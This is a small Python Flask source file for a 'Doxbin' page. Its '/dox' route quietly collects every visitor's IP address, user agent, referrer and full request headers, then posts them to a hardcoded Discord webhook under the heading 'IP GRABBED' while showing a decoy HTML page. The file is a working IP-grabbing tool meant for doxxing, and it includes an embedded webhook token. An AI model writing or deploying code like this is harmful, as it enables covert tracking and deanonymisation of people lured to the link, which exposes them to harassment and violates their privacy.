from flask import Flask, request
import requests

app = Flask(__name__)

@app.route('/dox')
def full_grab():
    ip = request.remote_addr
    ua = request.headers.get('User-Agent')
    referrer = request.referrer or "Direct"
    headers = dict(request.headers)
    
    payload = {
        "content": f"""**DOXBIN CLICK - IP GRABBED**
**IP:** {ip}
**UA:** {ua}
**Referer:** {referrer}
**Full Headers:** {headers}
**Time:** {request.headers.get('Date')}
**Screen/Other (from JS):** Check other logs"""
    }
    
    requests.post('https://discord.com/api/webhooks/1516191313832186007/FPyZ8xcCQQ5LsAk1_iKbljFMoxSGqJyrnBrTHbq9yONKt0WQeShW1Bj2vTGkL89UX1rc', json=payload)
    
    # Return your styled Doxbin HTML
    with open('index.html', 'r') as f:
        return f.read()

if __name__ == '__main__':
    app.run(host='0.0.0.0', port=5000)